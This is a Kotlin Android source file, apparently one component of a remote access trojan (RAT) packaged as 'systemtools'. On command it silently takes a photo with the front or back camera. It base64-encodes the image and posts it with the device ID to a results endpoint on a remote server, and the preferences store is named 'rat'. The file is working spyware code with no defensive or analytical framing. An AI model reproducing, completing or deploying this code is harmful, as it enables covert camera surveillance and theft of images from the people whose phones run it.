package com.sohan.systemtools

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Bundle
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import kotlinx.coroutines.*
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class CameraActivity : AppCompatActivity() {
    private var front = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        front = intent.getBooleanExtra("front", false)

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.CAMERA), 100)
            return
        }
        doCapture()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 100) doCapture()
        else finish()
    }

    private fun doCapture() {
        val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val targetFacing = if (front) CameraCharacteristics.LENS_FACING_FRONT else CameraCharacteristics.LENS_FACING_BACK
        val cameraId = cm.cameraIdList.firstOrNull {
            cm.getCameraCharacteristics(it).get(CameraCharacteristics.LENS_FACING) == targetFacing
        } ?: run { sendResult(null); return }

        val thread = HandlerThread("cam").also { it.start() }
        val handler = Handler(thread.looper)
        val chars = cm.getCameraCharacteristics(cameraId)
        val sizes = chars.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)?.getOutputSizes(ImageFormat.JPEG)
        val size = sizes?.maxByOrNull { it.width * it.height } ?: run { sendResult(null); return }
        val reader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 1)

        reader.setOnImageAvailableListener({ r ->
            val img = r.acquireLatestImage()
            if (img != null) {
                val buf = img.planes[0].buffer
                val bytes = ByteArray(buf.remaining())
                buf.get(bytes)
                img.close()
                val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                if (bmp != null) {
                    val maxDim = 1000
                    val scale = minOf(maxDim.toFloat() / bmp.width, maxDim.toFloat() / bmp.height, 1f)
                    val scaled = if (scale < 1f) Bitmap.createScaledBitmap(bmp, (bmp.width * scale).toInt(), (bmp.height * scale).toInt(), true) else bmp
                    val baos = ByteArrayOutputStream()
                    scaled.compress(Bitmap.CompressFormat.JPEG, 90, baos)
                    sendResult(Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP))
                } else sendResult(null)
            } else sendResult(null)
            r.close()
        }, handler)

        try {
            cm.openCamera(cameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    val req = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
                    req.addTarget(reader.surface)
                    camera.createCaptureSession(listOf(reader.surface), object : CameraCaptureSession.StateCallback() {
                        override fun onConfigured(session: CameraCaptureSession) {
                            session.capture(req.build(), null, handler)
                        }
                        override fun onConfigureFailed(session: CameraCaptureSession) { sendResult(null) }
                    }, handler)
                }
                override fun onDisconnected(camera: CameraDevice) {}
                override fun onError(camera: CameraDevice, error: Int) { sendResult(null) }
            }, handler)
        } catch (e: Exception) {
            e.printStackTrace()
            sendResult(null)
        }
    }

    private fun sendResult(b64: String?) {
        val prefs = getSharedPreferences("rat", MODE_PRIVATE)
        val deviceId = prefs.getString("id", "unknown") ?: "unknown"
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val payload = JSONObject().apply {
                    put("cmd", if (front) "camera_front" else "camera_back")
                    put("data", JSONObject().apply {
                        if (b64 != null) put("image", b64) else put("error", "capture failed")
                    })
                    put("created", System.currentTimeMillis())
                }
                NetClient().post("/results/$deviceId.json", payload.toString())
            } catch (e: Exception) { e.printStackTrace() }
            withContext(Dispatchers.Main) { finish() }
        }
    }
}
